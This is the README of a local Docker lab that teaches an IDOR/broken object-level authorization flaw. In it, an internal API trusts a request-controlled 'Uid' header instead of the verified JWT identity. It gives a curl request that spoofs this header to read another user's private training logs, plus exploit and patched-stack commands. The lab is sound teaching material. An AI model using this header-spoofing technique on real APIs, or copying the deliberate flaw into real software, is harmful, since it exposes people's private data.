# idor-header-auth

**Vulnerability class:** Object-level authorization failure (BOLA / IDOR) — API1:2023 / A01:2021.

A training-log service trusts a request-controlled `Uid` header on its internal API instead of the identity verified from the JWT. Authentication passes; authorization does not.

## Responsible use

This lab is for **learning on systems you own or are explicitly authorized to test**. Run it only locally inside this repo's Docker stack. Do not point these techniques at any system without permission.

## Quick start (vulnerable stack)

```bash
cd labs/idor-header-auth
docker compose up -d --build
```

Open **http://localhost:3002** and sign in:

| User | Email | Password |
|------|-------|----------|
| Attacker (1002) | `jordan.cyclist@training.invalid` | `training123` |
| Victim (1001) | `alex.runner@training.invalid` | `training123` |

The UI shows your own training logs. User 1002 will **not** see `post-op knee rehab` in the normal UI — that marker belongs to user 1001.

## Interactive attack (Burp / curl)

1. Log in at `:3002` as user 1002.
2. Capture the bearer token from DevTools (Application → Local Storage) or from Burp's proxy history on a `/api/training-logs` request.
3. Send a request **directly to the internal API**:

```bash
curl -s http://localhost:3001/api/training-logs \
  -H "Authorization: Bearer <your-token>" \
  -H "Uid: 1001"
```

The response contains `"user_id": 1001` and the note **`post-op knee rehab`** — another user's private training data returned under your valid session.

## Automated verification

```bash
pip install requests
python exploit/run.py
```

Expected: `[VULNERABLE] leaked user_id=1001`

## Patched stack

```bash
docker compose down
docker compose -f docker-compose.yml -f docker-compose.patched.yml up -d --build
python exploit/run.py --patched
```

Expected: `[PATCHED] exploit failed: got own user_id=1002`

The same Burp/curl request to `:3001` now returns only user 1002's logs.

## Services

| Port | Service |
|------|---------|
| 3002 | Web UI (React + Vite) |
| 3000 | Gateway (login + API proxy) |
| 3001 | Internal API (direct attack surface) |
| 5432 | PostgreSQL |

## Learn more

See [EXPLANATION.md](EXPLANATION.md) for the full architecture → attack → fix arc.
